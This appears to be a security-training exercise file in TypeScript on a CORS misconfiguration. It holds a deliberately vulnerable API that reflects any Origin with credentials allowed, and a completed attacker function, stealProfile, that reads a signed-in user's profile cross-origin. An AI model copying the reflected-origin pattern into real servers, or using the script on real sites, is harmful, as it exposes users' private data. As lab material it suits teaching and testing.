// Forge: CORS that trusts any caller. https://api.example.com answers a
// credentialed cross-origin request by echoing the Origin header into
// Access-Control-Allow-Origin, with Access-Control-Allow-Credentials: true.
// Every site passes that check, so a page on attacker.invalid reads the
// signed-in user's data. Write the attacker's script.
// Fetch section 3.3.5: "Generally speaking, both sharing responses and allowing
// requests with credentials is rather unsafe, and extreme care has to be taken
// to avoid the confused deputy problem."
//
//	page.fetch(url, { headers: { accept: "application/json" } })
//
// TODO:
//  1. Make stealProfile send the victim's cookie with its request, so that the
//     response is the victim's profile, and return the body text.
import type { Handler, Page } from "#kit/browser.ts";

export async function stealProfile(page: Page): Promise<string> {
	const response = await page.fetch("https://api.example.com/profile", { credentials: "include" });
	return response.text();
}

// The vulnerable API: the session cookie is SameSite=None because partner
// sites call it from the browser.
export function createApi(): Handler {
	const sessions = new Map<string, string>();
	return async (request) => {
		const url = new URL(request.url);
		const origin = request.headers.get("origin");
		const cors = new Headers();
		if (origin !== null) {
			cors.set("access-control-allow-origin", origin);
			cors.set("access-control-allow-credentials", "true");
			cors.set("access-control-allow-headers", "content-type");
		}
		if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: cors });
		if (request.method === "POST" && url.pathname === "/login") {
			const form = new URLSearchParams(await request.text());
			const id = crypto.randomUUID();
			sessions.set(id, form.get("username") ?? "");
			cors.set("set-cookie", `session=${id}; Path=/; Secure; HttpOnly; SameSite=None`);
			return new Response("signed in", { headers: cors });
		}
		const cookie = /(?:^|; )session=([^;]*)/.exec(request.headers.get("cookie") ?? "")?.[1] ?? "";
		const user = sessions.get(cookie);
		if (user === undefined) return new Response("anonymous", { status: 401, headers: cors });
		return Response.json({ user, email: `${user}@example.org` }, { headers: cors });
	};
}
